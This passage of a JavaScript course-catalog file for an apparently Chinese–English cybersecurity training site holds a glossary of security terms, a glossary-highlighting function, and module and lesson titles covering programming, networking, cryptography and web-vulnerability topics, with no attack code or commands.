// Course catalog. Lesson text and checkpoints are loaded by module and language.
const SECTION_CONTENT = {}, SECTION_CONTENT_EN = {};
const SECTION_CHECKPOINTS = {}, SECTION_CHECKPOINTS_EN = {};
const SECTION_TASKS = {}, SECTION_TASKS_EN = {};
const BEGINNER_LESSONS = ['prog-01-01', 'prog-01-02', 'prog-01-03', 'prog-01-04', 'prog-01-05'];

function registerLessonPack(language, data) {
  const articles = language === 'en' ? SECTION_CONTENT_EN : SECTION_CONTENT;
  const quizzes = language === 'en' ? SECTION_CHECKPOINTS_EN : SECTION_CHECKPOINTS;
  for (const [key, lesson] of Object.entries(data)) {
    articles[key] = lesson.html;
    quizzes[key] = lesson.checkpoints;
    if (lesson.task) (language === 'en' ? SECTION_TASKS_EN : SECTION_TASKS)[key] = lesson.task;
  }
}

const GLOSSARY = {
  "RFC": "Request for Comments，互联网工程任务组(IETF)发布的标准化文档，定义了互联网协议和技术规范。",
  "模逆元": "modular multiplicative inverse，对于整数 a 和模数 m，满足 (a · x) ≡ 1 (mod m) 的整数 x。用扩展欧几里得算法计算。",
  "欧拉函数": "Euler's totient function，记作 φ(n)，表示小于 n 且与 n 互质的正整数个数。若 n = p×q（p,q 为质数），则 φ(n) = (p-1)(q-1)。",
  "SUID": "Set User ID，Linux 文件权限位。当可执行文件设置了 SUID 位后，任何用户执行该文件时都以文件所有者的权限运行。是Linux提权的常见攻击面。",
  "半连接队列": "TCP 握手中服务器维护的一个队列，存放收到 SYN 但尚未完成三次握手的连接。SYN Flood 攻击通过发送大量伪造 SYN 消耗此队列。",
  "费马分解": "Fermat's factorization method，利用两个相近质数的乘积 n = p×q 可表示为平方差 n = a² - b² = (a+b)(a-b) 的性质。当 |p-q| 很小时极快。",
  "OWASP Top 10": "Open Web Application Security Project 发布的十大 Web 应用安全风险排名，是全球 Web 安全的事实标准。SQL注入常年位居榜首。",
  "XSS": "Cross-Site Scripting，跨站脚本攻击。攻击者将恶意脚本注入网页，当其他用户访问该页面时执行。分反射型、存储型和 DOM 型三类。",
  "CSP": "Content Security Policy，内容安全策略。HTTP 响应头，告诉浏览器哪些来源的内容（脚本/样式/图片等）可以加载执行，是防御 XSS 的关键机制。",
  "CSRF": "Cross-Site Request Forgery，跨站请求伪造。利用用户已登录的身份，在用户不知情的情况下以用户名义发送恶意请求。",
  "SSRF": "Server-Side Request Forgery，服务端请求伪造。攻击者诱使服务器向内部网络或本机发起请求，常用于探测内网服务和读取云元数据。",
  "ECB": "Electronic Codebook，最简单的分组密码工作模式。相同明文块在相同密钥下产生相同密文块（确定性加密），导致数据模式泄露，不推荐使用。",
  "CBC": "Cipher Block Chaining，密文分组链接模式。每个明文块先与前一个密文块 XOR 再加密，首个块与 IV（初始化向量）XOR。比 ECB 安全得多。",
  "IV": "Initialization Vector，初始化向量。CBC 等加密模式中使用的随机或伪随机值，确保相同明文在不同加密操作中产生不同密文。",
  "ARP": "Address Resolution Protocol，地址解析协议。将 IP 地址解析为 MAC 地址。由于无验证机制，容易受到 ARP 欺骗攻击。",
  "MITM": "Man-in-the-Middle，中间人攻击。攻击者在通信双方之间截获、篡改或伪造通信内容，而双方以为自己正在直接通信。",
  "XXE": "XML External Entity，XML 外部实体注入。利用 XML 解析器处理外部实体的功能读取本地文件、发起 SSRF 甚至执行远程代码。",
  "OSINT": "Open Source Intelligence，开源情报。通过公开渠道（搜索引擎/社交媒体/WHOIS/Shodan等）收集目标信息，是渗透测试的第一步。",
  "YARA": "一款恶意软件识别和分类工具，通过编写规则（字符串+条件表达式）来匹配文件特征。安全研究人员用于恶意软件家族分类和威胁狩猎。",
  "沙箱逃逸": "Sandbox Escape，恶意软件检测到自身在分析环境（虚拟机/沙箱）中运行时，隐藏恶意行为以避免被检测的技术。",
  "非对称加密": "Asymmetric Encryption，使用一对数学上相关但不相同的密钥：公钥（公开）用于加密，私钥（保密）用于解密。RSA 是最知名的非对称算法。",
  "对称加密": "Symmetric Encryption，加解密使用同一密钥。速度极快（比非对称快100-1000倍），适用于大批量数据。AES 是当前标准。",
  "缓冲区溢出": "Buffer Overflow，程序向缓冲区写入超出其容量的数据，覆盖相邻内存区域。可导致程序崩溃或执行攻击者注入的代码（shellcode）。被视为最经典的软件漏洞。",
  "shellcode": "一段用于利用软件漏洞的机器码（通常用汇编编写），目的是在目标系统上执行特定操作，最常见的是获取命令行 shell。",
  "WAF": "Web Application Firewall，Web应用防火墙。通过分析和过滤 HTTP 流量来防护 XSS/SQL注入等常见 Web 攻击。",
  "RCE": "Remote Code Execution，远程代码执行。攻击者能在目标服务器上执行任意代码，是最严重的漏洞类型之一。",
  "DDoS": "Distributed Denial of Service，分布式拒绝服务攻击。从多个来源同时向目标发起大量请求或流量，使目标服务不可用。SYN Flood 是经典的 DDoS 手法。",
  "公钥指数 e": "RSA 中公开的加密指数。常用值：65537（0x10001，费马质数 F4），因其二进制中只有两个1，模幂运算效率高且安全性好。",
  "Wiener 攻击": "针对 RSA 的一种攻击方法。当私钥 d 很小（d < n^(1/4)/3）时，可通过连分数展开在多项式时间内恢复 d。",
  "共模攻击": "Common Modulus Attack。用相同的模数 n 但不同的公钥指数 e1,e2 加密同一明文，且 gcd(e1,e2)=1 时，可不需私钥解密。",
  "Docker": "一种开源的应用容器引擎，基于 Linux 内核的 Namespace 与 Cgroups 技术，使应用能够以轻量级容器的形式在任何环境中一致运行。",
  "Kubernetes": "通常简称为 K8s，是 Google 开源的容器集群编排系统，负责自动化容器化应用的部署、弹性扩缩容和资源管理。",
  "K8s": "Kubernetes 的缩写（首字母 K 和尾字母 s 之间有 8 个字母），现代企业级云原生容器编排事实标准。",
  "IAM": "Identity and Access Management，身份与访问控制管理。公有云上用于控制用户、角色和微服务对云资源访问权限的核心组件。",
  "SIEM": "Security Information and Event Management，安全信息与事件管理系统。聚合企业全量日志并提供实时告警关联与分析的蓝队中枢。",
  "Volatility": "著名的开源高级内存数字取证分析框架，支持 Windows、Linux 与 macOS 物理内存镜像的进程树、网络连接与注入代码提取。",
  "C2": "Command and Control（命令与控制），攻击者用于对受感染受害者主机发送控制指令和接收回传数据的服务器信道。",
  "Namespace": "Linux 内核用于实现资源视图隔离的技术（包括 PID、网络、挂载点等），是容器运行环境隔离的底层核心。",
  "Cgroups": "Linux Control Groups，Linux 内核提供的用于限制、统计和隔离进程组所使用的物理资源（CPU、内存、I/O 等）的机制。",
  "Syslog": "标准的网络设备与 Unix/Linux 系统日志通信协议，用于集中传输和存储系统运行事件与安全审计记录。",
  "PCAP": "Packet Capture 数据包捕获文件格式，网络安全分析中用于记录、回溯和取证真实网络流量包的标准格式。",
  "eBPF": "Extended Berkeley Packet Filter，一种革命性的 Linux 内核技术，允许在不修改内核源码或加载内核模块的情况下，在内核空间安全高效地运行沙箱化可观测与安全检测程序。",
  "Falco": "由 Sysdig 开源的云原生运行时安全检测事实标准，通过捕获 Linux 内核系统调用并匹配安全规则，实时告警并阻断容器与 Kubernetes 集群内的黑客异常行为。",
  "Prefetch": "Windows 操作系统的预读取优化机制（存放于 C:\\Windows\\Prefetch），记录可执行文件的运行次数、历史时间戳与加载依赖，是主机数字取证的关键证据。",
  "Shimcache": "又称 AppCompatCache，Windows 应用程序兼容性缓存，保存在注册表中，忠实记录曾在系统上存在并运行过的二进制文件绝对路径、修改时间与元数据。",
  "ATT&CK": "MITRE ATT&CK 框架，基于真实网络攻击对抗沉淀的全球公开知识库，将黑客攻击战术与具体技术细分为 14 大阶段，用于威胁建模与防御评估。",
  "TTPs": "Tactics, Techniques, and Procedures（战术、技术与流程），描述网络攻击者行为模式的高级特征，位于威胁防御“痛苦之金字塔”的最顶端。"
};

function injectGlossary(html) {
  if (!html) return "";
  let result = html;
  if (typeof GLOSSARY === "undefined") return result;
  for (const [term, def] of Object.entries(GLOSSARY)) {
    if (/^[a-zA-Z]{1,2}$/.test(term)) continue;
    const escaped = term.replace(/[.*+?^${}()|[\]\\]/g, "\\$&");
    const isEnglish = !/[^\x00-\x7F]/.test(term);
    const regex = isEnglish
      ? new RegExp("\\b" + escaped + "\\b(?![^<]*>)", "g")
      : new RegExp("(?<![\\w\\$\\{}])" + escaped + "(?![\\w\\$\\{}])(?![^<]*>)", "g");
    result = result.replace(regex, '<span class="glossary" data-term="' + term + '">' + term + '</span>');
  }
  return result;
}

const MODULES = [
  {
    "id": "programming",
    "title": "编程基础",
    "titleEn": "Programming Fundamentals",
    "icon": "⌨",
    "color": "#00ff41",
    "desc": "Python 日志分析、文件处理、Socket 与 HTTP、Shell 自动化、C 内存安全、正则与安全数据结构",
    "descEn": "Python log analysis, file I/O, sockets and HTTP, Shell automation, C memory safety, regex, and security data structures",
    "chapters": [
      {
        "id": "prog-01",
        "title": "Python 入门：完成日志分析小工具",
        "titleEn": "Python starter path: build a log analysis tool",
        "difficulty": 1,
        "sections": [
          {
            "id": "prog-01-01",
            "title": "变量与类型：描述一条登录事件",
            "titleEn": "Variables and types: describe a login event",
            "type": "article",
            "contentKey": "prog-01-01",
            "quizVersion": 2,
            "hasTask": true
          },
          {
            "id": "prog-01-02",
            "title": "判断与循环：找出失败登录",
            "titleEn": "Decisions and loops: find failed logins",
            "type": "article",
            "contentKey": "prog-01-02",
            "quizVersion": 2,
            "hasTask": true
          },
          {
            "id": "prog-01-03",
            "title": "函数与返回值：复用一次判断",
            "titleEn": "Functions and return values: reuse a decision",
            "type": "article",
            "contentKey": "prog-01-03",
            "quizVersion": 2,
            "hasTask": true
          },
          {
            "id": "prog-01-04",
            "title": "文本与字典：按来源统计日志",
            "titleEn": "Text and dictionaries: count logs by source",
            "type": "article",
            "contentKey": "prog-01-04",
            "quizVersion": 1,
            "hasTask": true
          },
          {
            "id": "prog-01-05",
            "title": "异常处理：完成日志分析小工具",
            "titleEn": "Handle errors: finish your log analysis tool",
            "type": "article",
            "contentKey": "prog-01-05",
            "quizVersion": 1,
            "hasTask": true
          }
        ]
      },
      {
        "id": "prog-02",
        "title": "Python 进阶：从文件到网络",
        "titleEn": "Python beyond the basics: files to networks",
        "difficulty": 2,
        "sections": [
          {
            "id": "prog-02-01",
            "title": "文件读写与 JSON：保存日志分析结果",
            "titleEn": "File I/O and JSON: save the log analysis report",
            "type": "article",
            "contentKey": "prog-02-01",
            "quizVersion": 2
          },
          {
            "id": "prog-02-02",
            "title": "TCP Socket：连接探测与服务横幅",
            "titleEn": "TCP sockets: connection probes and service banners",
            "type": "article",
            "contentKey": "prog-02-02"
          },
          {
            "id": "prog-02-03",
            "title": "HTTP 客户端：用 Requests 读取日志报告",
            "titleEn": "HTTP clients: fetch the log report with Requests",
            "type": "article",
            "contentKey": "prog-02-03",
            "quizVersion": 2
          }
        ]
      },
      {
        "id": "prog-03",
        "title": "Linux Shell 脚本与安全自动化",
        "titleEn": "Linux Shell Scripting & Security Automation",
        "difficulty": 2,
        "sections": [
          {
            "id": "prog-03-01",
            "title": "管道流处理与三大文本利器 grep/sed/awk",
            "titleEn": "Pipes, Grep, Sed & Awk Text Processing",
            "type": "article",
            "contentKey": "prog-03-01"
          },
          {
            "id": "prog-03-02",
            "title": "Shell 变量逻辑与日志应急分析脚本",
            "titleEn": "Shell Scripting & Emergency Log Triaging",
            "type": "article",
            "contentKey": "prog-03-02"
          },
          {
            "id": "prog-03-03",
            "title": "Shell：自动化主机基线巡检",
            "titleEn": "Shell: automate a host baseline check",
            "type": "article",
            "contentKey": "prog-03-03"
          }
        ]
      },
      {
        "id": "prog-04",
        "title": "C 语言指针与底层内存安全",
        "titleEn": "C Language Pointers & Low-Level Memory Safety",
        "difficulty": 3,
        "sections": [
          {
            "id": "prog-04-01",
            "title": "C 内存布局与指针算术",
            "titleEn": "C memory layout and pointer arithmetic",
            "type": "article",
            "contentKey": "prog-04-01",
            "quizVersion": 2
          },
          {
            "id": "prog-04-02",
            "title": "堆内存管理、Use-After-Free 与 Double Free",
            "titleEn": "Heap memory, use-after-free and double free",
            "type": "article",
            "contentKey": "prog-04-02"
          },
          {
            "id": "prog-04-03",
            "title": "栈缓冲区溢出与安全字符串读入",
            "titleEn": "Stack buffer overflows and bounded string input",
            "type": "article",
            "contentKey": "prog-04-03"
          }
        ]
      },
      {
        "id": "prog-05",
        "title": "正则表达式与模式匹配防御",
        "titleEn": "Regular Expressions & Pattern Matching Defense",
        "difficulty": 2,
        "sections": [
          {
            "id": "prog-05-01",
            "title": "正则元字符、捕获组与安全规则构建",
            "titleEn": "Regex Metacharacters, Groups & Detection Rules",
            "type": "article",
            "contentKey": "prog-05-01"
          },
          {
            "id": "prog-05-02",
            "title": "正则回溯陷阱与 ReDoS 拒绝服务防御",
            "titleEn": "Catastrophic Backtracking & ReDoS Mitigation",
            "type": "article",
            "contentKey": "prog-05-02"
          }
        ]
      },
      {
        "id": "prog-06",
        "title": "高并发与异步扫描架构",
        "titleEn": "High-Concurrency & Asynchronous Scanning Architectures",
        "difficulty": 3,
        "sections": [
          {
            "id": "prog-06-01",
            "title": "多线程、多进程与 GIL 锁竞争解析",
            "titleEn": "Multi-Threading, Multi-Processing & GIL Constraints",
            "type": "article",
            "contentKey": "prog-06-01"
          },
          {
            "id": "prog-06-02",
            "title": "Asyncio 事件循环与超大规模端口扫描",
            "titleEn": "Asyncio Event Loops & High-Performance Scanning",
            "type": "article",
            "contentKey": "prog-06-02"
          }
        ]
      },
      {
        "id": "prog-07",
        "title": "安全算法与数据结构实战",
        "titleEn": "Security Algorithms & Data Structures in Practice",
        "difficulty": 3,
        "sections": [
          {
            "id": "prog-07-01",
            "title": "位运算黑魔法与 Shellcode 异或混淆",
            "titleEn": "Bitwise Manipulation & Shellcode XOR Encoding",
            "type": "article",
            "contentKey": "prog-07-01"
          },
          {
            "id": "prog-07-02",
            "title": "图的遍历：用 BFS 理解权限路径",
            "titleEn": "Graph traversal: BFS and privilege paths",
            "type": "article",
            "contentKey": "prog-07-02"
          }
        ]
      }
    ]
  },
  {
    "id": "network",
    "title": "计算机网络",
    "titleEn": "Computer Networking",
    "icon": "🌐",
    "color": "#ffd54f",
    "desc": "从物理层到应用层，掌握 TCP/IP 核心协议与网络安全攻防",
    "descEn": "From physical layer to application layer, master core TCP/IP protocols and network security.",
    "chapters": [
      {
        "id": "net-01",
        "title": "TCP/IP 协议栈与底层通信",
        "titleEn": "TCP/IP Stack & Low-Level Protocols",
        "sections": [
          {
            "id": "net-01-01",
            "title": "OSI 与 TCP/IP 分层模型",
            "titleEn": "OSI & TCP/IP Layer Models",
            "contentKey": "net-01-01"
          },
          {
            "id": "net-01-02",
            "title": "TCP 握手挥手与状态机",
            "titleEn": "TCP Handshake, Teardown & State Machine",
            "contentKey": "net-01-02"
          },
          {
            "id": "net-01-03",
            "title": "TCP/IP 核心协议攻击",
            "titleEn": "TCP/IP Protocol Attacks & Defenses",
            "contentKey": "net-01-03"
          }
        ]
      },
      {
        "id": "net-02",
        "title": "Wireshark 流量分析与取证",
        "titleEn": "Wireshark Traffic Analysis & Forensics",
        "sections": [
          {
            "id": "net-02-01",
            "title": "Wireshark 捕获与显示过滤",
            "titleEn": "Wireshark Capture & Display Filters",
            "contentKey": "net-02-01",
            "quizVersion": 2
          },
          {
            "id": "net-02-02",
            "title": "TCP 流重组与 TLS 解密条件",
            "titleEn": "TCP stream reassembly and TLS decryption requirements",
            "contentKey": "net-02-02",
            "quizVersion": 2
          },
          {
            "id": "net-02-03",
            "title": "网络攻击流量特征识别",
            "titleEn": "Malicious Traffic Pattern Recognition",
            "contentKey": "net-02-03"
          }
        ]
      },
      {
        "id": "net-03",
        "title": "DNS 安全与攻击防御",
        "titleEn": "DNS Security & Attack Defenses",
        "sections": [
          {
            "id": "net-03-01",
            "title": "DNS 解析原理与核心记录",
            "titleEn": "DNS Resolution & Resource Records",
            "contentKey": "net-03-01"
          },
          {
            "id": "net-03-02",
            "title": "DNS 投毒与安全防御",
            "titleEn": "DNS Cache Poisoning & DNSSEC",
            "contentKey": "net-03-02"
          },
          {
            "id": "net-03-03",
            "title": "DNS 隐蔽隧道与数据外发",
            "titleEn": "DNS Covert Tunneling & Detection",
            "contentKey": "net-03-03"
          }
        ]
      },
      {
        "id": "net-04",
        "title": "HTTP/HTTPS 协议与加密安全",
        "titleEn": "HTTP/HTTPS Protocols & TLS Security",
        "sections": [
          {
            "id": "net-04-01",
            "title": "HTTP 报文解剖与状态码字典",
            "titleEn": "HTTP Anatomy & Status Codes Cheat Sheet",
            "contentKey": "net-04-01"
          },
          {
            "id": "net-04-02",
            "title": "Cookie 属性与同源策略",
            "titleEn": "Cookie Security Attributes & Same-Origin Policy",
            "contentKey": "net-04-02"
          },
          {
            "id": "net-04-03",
            "title": "TLS 握手时序与 PKI 体系",
            "titleEn": "TLS 1.2/1.3 Handshake & PKI Certificates",
            "contentKey": "net-04-03"
          }
        ]
      },
      {
        "id": "net-05",
        "title": "网络边界防御：防火墙与 IDS/IPS",
        "titleEn": "Perimeter Defense: Firewalls & IDS/IPS",
        "sections": [
          {
            "id": "net-05-01",
            "title": "包过滤与下一代防火墙",
            "titleEn": "Packet Filtering, Stateful Inspection & NGFW",
            "contentKey": "net-05-01"
          },
          {
            "id": "net-05-02",
            "title": "IDS/IPS 原理与检测规则",
            "titleEn": "IDS/IPS Architecture & Detection Rules",
            "contentKey": "net-05-02"
          },
          {
            "id": "net-05-03",
            "title": "防火墙绕过与 NAT 穿透",
            "titleEn": "Firewall Evasion & NAT Traversal",
            "contentKey": "net-05-03"
          }
        ]
      }
    ]
  },
  {
    "id": "cryptography",
    "title": "密码学与现代安全应用",
    "titleEn": "Cryptography & Modern Applications",
    "icon": "🔐",
    "color": "#b388ff",
    "desc": "从古典字频分析到 RSA/ECC、哈希长度扩展、国密体系与抗量子格密码学",
    "descEn": "From classical frequency analysis to RSA/ECC, hash length extension, national ciphers & post-quantum lattice cryptography.",
    "chapters": [
      {
        "id": "crypto-01",
        "title": "古典密码与密码分析",
        "titleEn": "Classical Ciphers & Cryptanalysis",
        "difficulty": 1,
        "sections": [
          {
            "id": "crypto-01-01",
            "title": "单表置换密码与英文字频分析",
            "titleEn": "Monoalphabetic Ciphers & Frequency Analysis",
            "contentKey": "crypto-01-01"
          },
          {
            "id": "crypto-01-02",
            "title": "多表代换密码与 Kasiski 测试",
            "titleEn": "Polyalphabetic Ciphers & Kasiski Test",
            "contentKey": "crypto-01-02"
          },
          {
            "id": "crypto-01-03",
            "title": "一次性密码本 (OTP) 与完善保密性",
            "titleEn": "One-Time Pad & Perfect Secrecy",
            "contentKey": "crypto-01-03"
          }
        ]
      },
      {
        "id": "crypto-02",
        "title": "现代对称加密体系",
        "titleEn": "Modern Symmetric Cryptography",
        "difficulty": 2,
        "sections": [
          {
            "id": "crypto-02-01",
            "title": "Feistel 结构与 DES/3DES 密码演进",
            "titleEn": "Feistel Networks & DES/3DES",
            "contentKey": "crypto-02-01"
          },
          {
            "id": "crypto-02-02",
            "title": "AES 算法底层原理：S 盒、行移位与列混淆",
            "titleEn": "AES Architecture: S-Box & Transformations",
            "contentKey": "crypto-02-02"
          },
          {
            "id": "crypto-02-03",
            "title": "分组加密工作模式与 Padding Oracle 攻击",
            "titleEn": "Cipher Modes & Padding Oracle Attack",
            "contentKey": "crypto-02-03"
          }
        ]
      },
      {
        "id": "crypto-03",
        "title": "非对称加密与公钥密码学",
        "titleEn": "Asymmetric Cryptography & PKI",
        "difficulty": 3,
        "sections": [
          {
            "id": "crypto-03-01",
            "title": "Diffie-Hellman 密钥交换与离散对数难题",
            "titleEn": "Diffie-Hellman Key Exchange & DLP",
            "contentKey": "crypto-03-01"
          },
          {
            "id": "crypto-03-02",
            "title": "RSA 数学原理与欧拉定理深度解密",
            "titleEn": "RSA Foundations & Euler's Totient Theorem",
            "contentKey": "crypto-03-02"
          },
          {
            "id": "crypto-03-03",
            "title": "RSA 典型攻击与 CTF 漏洞实战",
            "titleEn": "RSA Attack Vectors & CTF Challenges",
            "contentKey": "crypto-03-03"
          }
        ]
      },
      {
        "id": "crypto-04",
        "title": "加密哈希函数与消息认证码",
        "titleEn": "Cryptographic Hash Functions & MAC",
        "difficulty": 2,
        "sections": [
          {
            "id": "crypto-04-01",
            "title": "哈希函数家族：MD5、SHA-1 到 SHA-2/SHA-3",
            "titleEn": "Hash Families: MD5, SHA-2 & SHA-3",
            "contentKey": "crypto-04-01"
          },
          {
            "id": "crypto-04-02",
            "title": "哈希长度扩展攻击与 HMAC 消息认证码",
            "titleEn": "Length Extension Attack & HMAC",
            "contentKey": "crypto-04-02"
          },
          {
            "id": "crypto-04-03",
            "title": "安全密码存储哈希：bcrypt、PBKDF2 与 Argon2",
            "titleEn": "Secure Password Hashing: bcrypt & Argon2",
            "contentKey": "crypto-04-03"
          }
        ]
      },
      {
        "id": "crypto-05",
        "title": "数字签名与公钥基础设施",
        "titleEn": "Digital Signatures & PKI",
        "difficulty": 3,
        "sections": [
          {
            "id": "crypto-05-01",
            "title": "数字签名机制：RSA-PSS 与 ECDSA",
            "titleEn": "Digital Signature Schemes: RSA-PSS & ECDSA",
            "contentKey": "crypto-05-01"
          },
          {
            "id": "crypto-05-02",
            "title": "X.509 数字证书体系与信任链漫游",
            "titleEn": "X.509 Certificates & Chain of Trust",
            "contentKey": "crypto-05-02"
          },
          {
            "id": "crypto-05-03",
            "title": "证书透明度 (CT) 与公钥钉扎 (Pinning)",
            "titleEn": "Certificate Transparency & Key Pinning",
            "contentKey": "crypto-05-03"
          }
        ]
      },
      {
        "id": "crypto-06",
        "title": "现代前沿密码学与国密体系",
        "titleEn": "Modern Advanced Cryptography & Standards",
        "difficulty": 3,
        "sections": [
          {
            "id": "crypto-06-01",
            "title": "国密算法体系：SM2、SM3 与 SM4 实战速查",
            "titleEn": "National Commercial Ciphers: SM2, SM3 & SM4",
            "contentKey": "crypto-06-01"
          },
          {
            "id": "crypto-06-02",
            "title": "零知识证明 (ZKP) 与同态加密 (FHE)",
            "titleEn": "Zero-Knowledge Proofs & Homomorphic Encryption",
            "contentKey": "crypto-06-02"
          },
          {
            "id": "crypto-06-03",
            "title": "后量子密码：威胁模型与 NIST 标准",
            "titleEn": "Post-quantum cryptography: threat model and NIST standards",
            "contentKey": "crypto-06-03",
            "quizVersion": 2
          }
        ]
      }
    ]
  },
  {
    "id": "websec",
    "title": "Web 安全",
    "titleEn": "Web Security",
    "icon": "🕸",
    "color": "#ff4466",
    "desc": "OWASP Top 10 漏洞原理、利用技术与防御策略",
    "descEn": "OWASP Top 10 vulnerability principles, exploitation & defense strategies",
    "chapters": [
      {
        "id": "web-01",
        "title": "SQL 注入系统攻防",
        "titleEn": "SQL Injection Defense & Attack",
        "difficulty": 2,
        "sections": [
          {
            "id": "web-01-01",
            "title": "SQL 注入防护：参数绑定与条件分组",
            "titleEn": "SQL injection prevention: binding values and grouping conditions",
            "type": "article",
            "contentKey": "web-01-01",
            "quizVersion": 2
          },
          {
            "id": "web-01-02",
            "title": "安全查询：输入类型、解码与参数绑定",
            "titleEn": "Safe queries: input types, decoding, and binding",
            "type": "article",
            "contentKey": "web-01-02",
            "quizVersion": 2
          },
          {
            "id": "web-01-03",
            "title": "联合查询注入：测列与拖库",
            "titleEn": "UNION Query Injection & Extraction",
            "type": "article",
            "contentKey": "web-01-03"
          },
          {
            "id": "web-01-04",
            "title": "报错注入：UpdateXml 显错实战",
            "titleEn": "Error-Based Injection (UpdateXml)",
            "type": "article",
            "contentKey": "web-01-04"
          },
          {
            "id": "web-01-05",
            "title": "布尔盲注：真假判定与二分截取",
            "titleEn": "Boolean-Based Blind Injection",
            "type": "article",
            "contentKey": "web-01-05"
          },
          {
            "id": "web-01-06",
            "title": "时间盲注：SLEEP 延时静默探测",
            "titleEn": "Time-Based Blind Injection",
            "type": "article",
            "contentKey": "web-01-06"
          },
          {
            "id": "web-01-07",
            "title": "宽字节注入与二次注入黑魔法",
            "titleEn": "Wide-Byte & Second-Order SQLi",
            "type": "article",
            "contentKey": "web-01-07"
          },
          {
            "id": "web-01-08",
            "title": "SQL 注入终极防御：PDO 预编译",
            "titleEn": "Ultimate Defense: PDO Prepared",
            "type": "article",
            "contentKey": "web-01-08"
          }
        ]
      },
      {
        "id": "web-02",
        "title": "操作系统命令注入",
        "titleEn": "OS Command Injection",
        "difficulty": 2,
        "sections": [
          {
            "id": "web-02-01",
            "title": "命令注入大白话原理与管道连接符",
            "titleEn": "Command Injection Fundamentals & Piping",
            "type": "article",
            "contentKey": "web-02-01"
          },
          {
            "id": "web-02-02",
            "title": "命令注入过滤绕过与混淆技巧",
            "titleEn": "Command Injection Bypass & Obfuscation",
            "type": "article",
            "contentKey": "web-02-02"
          },
          {
            "id": "web-02-03",
            "title": "命令注入终极防御：参数化与架构隔离",
            "titleEn": "Command Injection Ultimate Defense",
            "type": "article",
            "contentKey": "web-02-03"
          }
        ]
      },
      {
        "id": "web-03",
        "title": "XML 外部实体注入 (XXE)",
        "titleEn": "XML External Entity (XXE)",
        "difficulty": 2,
        "sections": [
          {
            "id": "web-03-01",
            "title": "XXE 基础：XML 结构与 DTD 实体机制",
            "titleEn": "XXE Fundamentals: XML & DTD Entities",
            "type": "article",
            "contentKey": "web-03-01"
          },
          {
            "id": "web-03-02",
            "title": "XXE 实战：文件读取、SSRF 与 Blind OOB",
            "titleEn": "XXE Exploitation: File Retrieval & OOB",
            "type": "article",
            "contentKey": "web-03-02"
          },
          {
            "id": "web-03-03",
            "title": "XXE 终极防御：禁用 DTD 与各语言配置",
            "titleEn": "Ultimate XXE Defense: Disabling DTD",
            "type": "article",
            "contentKey": "web-03-03"
          }
        ]
      },
      {
        "id": "web-04",
        "title": "XSS 跨站脚本攻击",
        "titleEn": "Cross-Site Scripting (XSS)",
        "difficulty": 2,
        "sections": [
          {
            "id": "web-04-01",
            "title": "XSS 大白话原理与三大类型对照",
            "titleEn": "XSS Fundamentals & Three Core Types",
            "type": "article",
            "contentKey": "web-04-01"
          },
          {
            "id": "web-04-02",
            "title": "XSS 绕过技巧与事件属性黑魔法",
            "titleEn": "XSS Bypass Techniques & Event Handlers",
            "type": "article",
            "contentKey": "web-04-02"
          },
          {
            "id": "web-04-03",
            "title": "XSS 终极防御：上下文转义与 CSP 策略",
            "titleEn": "Ultimate XSS Defense: Escaping & CSP",
            "type": "article",
            "contentKey": "web-04-03"
          }
        ]
      },
      {
        "id": "web-05",
        "title": "CSRF 与 SSRF 系统攻防",
        "titleEn": "CSRF & SSRF Defense & Exploitation",
        "difficulty": 2,
        "sections": [
          {
            "id": "web-05-01",
            "title": "CSRF 大白话原理与漏洞 PoC 自动生成",
            "titleEn": "CSRF Fundamentals & PoC Automation",
            "type": "article",
            "contentKey": "web-05-01"
          },
          {
            "id": "web-05-02",
            "title": "CSRF 防御：Cookie 策略与请求令牌",
            "titleEn": "CSRF defense: cookie policy and request tokens",
            "type": "article",
            "contentKey": "web-05-02",
            "quizVersion": 2
          },
          {
            "id": "web-05-03",
            "title": "SSRF 大白话原理与内网探测/云元数据盗取",
            "titleEn": "SSRF Fundamentals & Cloud Metadata Theft",
            "type": "article",
            "contentKey": "web-05-03"
          },
          {
            "id": "web-05-04",
            "title": "SSRF 绕过技巧：DNS Rebinding 与特殊 IP 变形",
            "titleEn": "SSRF Bypasses: DNS Rebinding & IP Tricks",
            "type": "article",
            "contentKey": "web-05-04"
          },
          {
            "id": "web-05-05",
            "title": "SSRF 防御：校验目的地与限制出站访问",
            "titleEn": "SSRF defense: validate destinations and restrict egress",
            "type": "article",
            "contentKey": "web-05-05",
            "quizVersion": 2
          }
        ]
      },
      {
        "id": "web-06",
        "title": "文件上传漏洞系统攻防",
        "titleEn": "File Upload Vulnerabilities & Defense",
        "difficulty": 2,
        "sections": [
          {
            "id": "web-06-01",
            "title": "文件上传大白话原理与前端绕过 / MIME 伪造",
            "titleEn": "File Upload Fundamentals & MIME Spoofing",
            "type": "article",
            "contentKey": "web-06-01"
          },
          {
            "id": "web-06-02",
            "title": "文件上传黑名单突破：特殊后缀与配置文件 (.htaccess/.user.ini)",
            "titleEn": "Blacklist Bypasses & Server Config Overrides",
            "type": "article",
            "contentKey": "web-06-02"
          },
          {
            "id": "web-06-03",
            "title": "图片马制作、二次渲染绕过与条件竞争",
            "titleEn": "Webshell Polyglots & Race Conditions",
            "type": "article",
            "contentKey": "web-06-03"
          },
          {
            "id": "web-06-04",
            "title": "文件上传终极防御：存储分离、重命名与执行权限剥离",
            "titleEn": "Ultimate Upload Defense: Isolation & Renaming",
            "type": "article",
            "contentKey": "web-06-04"
          }
        ]
      },
      {
        "id": "web-07",
        "title": "反序列化漏洞系统攻防",
        "titleEn": "Insecure Deserialization & POP Chains",
        "difficulty": 3,
        "sections": [
          {
            "id": "web-07-01",
            "title": "反序列化大白话原理与 PHP 核心魔术方法",
            "titleEn": "Deserialization Fundamentals & PHP Magic Methods",
            "type": "article",
            "contentKey": "web-07-01"
          },
          {
            "id": "web-07-02",
            "title": "PHP POP 链构造实战与对象注入",
            "titleEn": "PHP POP Chain Construction & Object Injection",
            "type": "article",
            "contentKey": "web-07-02"
          },
          {
            "id": "web-07-03",
            "title": "Java 原生反序列化与 Commons Collections 链",
            "titleEn": "Java Deserialization & Commons Collections Chains",
            "type": "article",
            "contentKey": "web-07-03"
          },
          {
            "id": "web-07-04",
            "title": "Python pickle 危险特性与反序列化终极防御",
            "titleEn": "Python Pickle Mechanics & Ultimate Defense",
            "type": "article",
            "contentKey": "web-07-04"
          }
        ]
      },
      {
        "id": "web-08",
        "title": "SSTI 模板注入系统攻防",
        "titleEn": "Server-Side Template Injection (SSTI)",
        "difficulty": 3,
        "sections": [
          {
            "id": "web-08-01",
            "title": "SSTI 大白话原理与模板引擎识别",
            "titleEn": "SSTI Fundamentals & Engine Detection",
            "type": "article",
            "contentKey": "web-08-01"
          },
